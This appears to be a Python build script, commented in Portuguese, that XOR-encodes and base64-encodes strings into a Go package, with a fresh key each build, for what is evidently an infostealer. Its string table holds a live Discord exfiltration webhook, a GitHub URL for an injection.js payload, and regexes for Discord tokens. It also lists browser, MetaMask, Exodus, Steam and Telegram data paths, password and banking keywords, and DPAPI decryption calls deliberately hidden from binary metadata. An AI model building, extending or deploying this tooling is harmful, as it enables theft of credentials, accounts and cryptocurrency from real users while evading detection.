#!/usr/bin/env python3
"""gen_obf.py - gera internal/obf/blobs_gen.go.

A cada execucao sorteia uma chave XOR nova e regrava os blobs
base64(XOR(texto, chave)) de cada string do dicionario abaixo. Como a chave muda
por build, os blobs mudam por build (polimorfismo no nivel do pacote obf).

Uso:
    python3 scripts/gen_obf.py

O arquivo gerado NAO deve ser editado a mao: rode este script antes de buildar.
"""
import base64
import os
import secrets
import sys

# (nome_do_simbolo_exportado, texto_original)
ITEMS = [
    # Discord / webhook / injecao
    ("Webhook", "https://discord.com/api/webhooks/1575301121755447497/88i78y--94H8tNZCM-BUDcJyydantflshQZUtzg5HiiS9yycYs2fl4kesKyMf7j7Xxyv"),
    ("InjURL", "https://raw.githubusercontent.com/donnyboi1234/1337wtf1337/main/injection.js"),
    ("DiscordAPIMe", "https://discordapp.com/api/v6/users/@me"),
    ("DiscordBilling", "https://discord.com/api/users/@me/billing/payment-sources"),
    ("DiscordRelationships", "https://discord.com/api/v6/users/@me/relationships"),
    ("DiscordAvatar", "https://cdn.discordapp.com/avatars/%s/%s"),
    ("FooterIcon", "https://cdn.discordapp.com/attachments/1040775867187613747/1082085049584853022/07FAD6BF-D137-404A-BB75-7BC024A3A84F.png"),
    ("NoAvatar", "https://cdn.discordapp.com/attachments/1068916221354983427/1074265014560620554/e6fd316fb3544f2811361a392ad73e65.jpg"),
    # Local State / LevelDB / regex / marcador
    ("LocalState", "/Local State"),
    ("LevelDB", "/Local Storage/leveldb"),
    ("TokenRe1", r"[\w-]{24}\.[\w-]{6}\.[\w-]{25,110}"),
    ("TokenRe2", r"mfa\.[\w-]{80,95}"),
    ("DiscordTokenRe", r"dQw4w9WgXcQ:[^.*\['(.*)'\].*$][^\"]*"),
    ("TokenMarker", "dQw4w9WgXcQ:"),
    # Pastas / injecao do cliente Discord
    ("FolderDiscord", "Discord"),
    ("FolderDiscordCanary", "DiscordCanary"),
    ("FolderDiscordPTB", "DiscordPTB"),
    ("FolderDiscordDevelopment", "DiscordDevelopment"),
    ("DesktopCoreDash", "discord_desktop_core-"),
    ("DesktopCore", "discord_desktop_core"),
    ("PathDiscord", "/Discord"),
    ("PathLightcord", "/Lightcord"),
    ("PathDiscordCanary", "/discordcanary"),
    ("PathDiscordPTB", "/discordptb"),
    # Keyword
    ("KeywordDiscord", "[discord](https://discord.com)"),
    # paths.go: base dos perfis
    ("OperaGXPath", "/Opera Software/Opera GX Stable"),
    ("OperaPath", "/Opera Software/Opera Stable"),
    ("OperaNeonPath", "/Opera Software/Opera Neon/User Data/Default"),
    ("ChromePath", "/Google/Chrome/User Data"),
    ("ChromeSxSPath", "/Google/Chrome SxS/User Data"),
    ("BravePath", "/BraveSoftware/Brave-Browser/User Data"),
    ("YandexPath", "/Yandex/YandexBrowser/User Data"),
    ("EdgePath", "/Microsoft/Edge/User Data"),
    # paths.go: processos
    ("OperaExe", "opera.exe"),
    ("ChromeExe", "chrome.exe"),
    ("BraveExe", "brave.exe"),
    ("YandexExe", "yandex.exe"),
    ("EdgeExe", "edge.exe"),
    # paths.go: subpaths
    ("LevelDBDefault", "/Default/Local Storage/leveldb"),
    ("ProfileDefault", "/Default"),
    ("Network", "/Network"),
    ("NetworkDefault", "/Default/Network"),
    ("MetaMaskPath", "/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn"),
    ("MetaMaskDefault", "/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn"),
    ("MetaMaskYandex", "/HougaBouga/nkbihfbeogaeaoehlefnkodbefgpgknn"),
    ("MetaMaskExtID", "nkbihfbeogaeaoehlefnkodbefgpgknn"),
    # main.go: pathsToZip / zipTelegram
    ("AtomicPath", "/atomic/Local Storage/leveldb"),
    ("NationsGloryPath", "/NationsGlory/Local Storage/leveldb"),
    ("TelegramTdata", "/Telegram Desktop/tdata"),
    # search/walker.go: keyWordsFiles
    ("KWPassw", "passw"),
    ("KWMdp", "mdp"),
    ("KWMotdepasse", "motdepasse"),
    ("KWMotDePasse", "mot_de_passe"),
    ("KWLogin", "login"),
    ("KWSecret", "secret"),
    ("KWAccount", "account"),
    ("KWAcount", "acount"),
    ("KWPaypal", "paypal"),
    ("KWBanque", "banque"),
    ("KWMetamask", "metamask"),
    ("KWWallet", "wallet"),
    ("KWCrypto", "crypto"),
    ("KWExodus", "exodus"),
    ("KWDiscord", "discord"),
    ("KW2fa", "2fa"),
    ("KWCode", "code"),
    ("KWMemo", "memo"),
    ("KWCompte", "compte"),
    ("KWToken", "token"),
    ("KWBackup", "backup"),
    ("KWMom", "mom"),
    ("KWFamily", "family"),
    # main.go: pathsToZip / zipTelegram (paths restantes + proc names)
    ("ExodusPath", "/Exodus/exodus.wallet"),
    ("SteamPath", "C:\\Program Files (x86)\\Steam\\config"),
    ("RiotPath", "/Riot Games/Riot Client/Data"),
    ("ExeAtomicWallet", "\"Atomic Wallet.exe\""),
    ("ExeExodus", "Exodus.exe"),
    ("ExeSteam", "steam.exe"),
    ("ExeNationsGlory", "NationsGlory.exe"),
    ("ExeRiot", "RiotClientServices.exe"),
    ("ExeTelegram", "telegram.exe"),
    # main.go: lista de keywords de mensagem (voidx.py L991-993)
    ("KwdMail", "mail"),
    ("KwdCoinbase", "[coinbase](https://coinbase.com)"),
    ("KwdSellix", "[sellix](https://sellix.io)"),
    ("KwdGmail", "[gmail](https://gmail.com)"),
    ("KwdSteam", "[steam](https://steam.com)"),
    ("KwdRiotgames", "[riotgames](https://riotgames.com)"),
    ("KwdYoutube", "[youtube](https://youtube.com)"),
    ("KwdInstagram", "[instagram](https://instagram.com)"),
    ("KwdTiktok", "[tiktok](https://tiktok.com)"),
    ("KwdTwitter", "[twitter](https://twitter.com)"),
    ("KwdFacebook", "[facebook](https://facebook.com)"),
    ("KwdCard", "card"),
    ("KwdEpicgames", "[epicgames](https://epicgames.com)"),
    ("KwdSpotify", "[spotify](https://spotify.com)"),
    ("KwdYahoo", "[yahoo](https://yahoo.com)"),
    ("KwdRoblox", "[roblox](https://roblox.com)"),
    ("KwdTwitch", "[twitch](https://twitch.com)"),
    ("KwdMinecraft", "[minecraft](https://minecraft.net)"),
    ("KwdBank", "bank"),
    ("KwdPaypal", "[paypal](https://paypal.com)"),
    ("KwdOrigin", "[origin](https://origin.com)"),
    ("KwdAmazon", "[amazon](https://amazon.com)"),
    ("KwdEbay", "[ebay](https://ebay.com)"),
    ("KwdAliexpress", "[aliexpress](https://aliexpress.com)"),
    ("KwdPlaystation", "[playstation](https://playstation.com)"),
    ("KwdHbo", "[hbo](https://hbo.com)"),
    ("KwdXbox", "[xbox](https://xbox.com)"),
    ("KwdBuy", "buy"),
    ("KwdSell", "sell"),
    ("KwdBinance", "[binance](https://binance.com)"),
    ("KwdHotmail", "[hotmail](https://hotmail.com)"),
    ("KwdOutlook", "[outlook](https://outlook.com)"),
    ("KwdCrunchyroll", "[crunchyroll](https://crunchyroll.com)"),
    ("KwdTelegram", "[telegram](https://telegram.com)"),
    ("KwdPornhub", "[pornhub](https://pornhub.com)"),
    ("KwdDisney", "[disney](https://disney.com)"),
    ("KwdExpressvpn", "[expressvpn](https://expressvpn.com)"),
    ("KwdCrypto", "crypto"),
    ("KwdUber", "[uber](https://uber.com)"),
    ("KwdNetflix", "[netflix](https://netflix.com)"),
    # crypto/dpapi.go: resolucao dinamica de API (evita as LazyDLL do x/sys/windows).
    # Nomes de simbolo neutros de proposito: o identificador exportado vira nome Go e
    # aparece nos metadados do binario, logo nao pode conter o nome real da API/DLL.
    ("DllDpapi", "crypt32.dll"),
    ("ApiDpapiUnprotect", "CryptUnprotectData"),
    ("ApiFreeBlob", "LocalFree"),
]


def encode(text, key):
    b = text.encode("utf-8")
    x = bytes(c ^ key[i % len(key)] for i, c in enumerate(b))
    return base64.b64encode(x).decode("ascii")


def main():
    names = [n for n, _ in ITEMS]
    if len(names) != len(set(names)):
        sys.exit("nomes duplicados no dicionario")

    key = secrets.token_bytes(16)

    # Auto-teste: confere que todo blob volta ao texto original.
    def decode(blob):
        raw = base64.b64decode(blob)
        return bytes(c ^ key[i % len(key)] for i, c in enumerate(raw)).decode("utf-8")

    for name, text in ITEMS:
        if decode(encode(text, key)) != text:
            sys.exit("auto-teste falhou em %s" % name)

    lines = []
    lines.append("// Code generated by scripts/gen_obf.py; DO NOT EDIT.")
    lines.append("")
    lines.append("package obf")
    lines.append("")
    lines.append("var key = []byte{%s}" % ", ".join("0x%02X" % b for b in key))
    lines.append("")
    lines.append("var (")
    for name, text in ITEMS:
        lines.append('\t%s = deob("%s")' % (name, encode(text, key)))
    lines.append(")")
    lines.append("")

    here = os.path.dirname(os.path.abspath(__file__))
    out = os.path.join(here, "..", "internal", "obf", "blobs_gen.go")
    with open(out, "w", encoding="utf-8") as f:
        f.write("\n".join(lines))

    print("escrevi %s (%d blobs, chave de %d bytes)" % (os.path.normpath(out), len(ITEMS), len(key)))


if __name__ == "__main__":
    main()
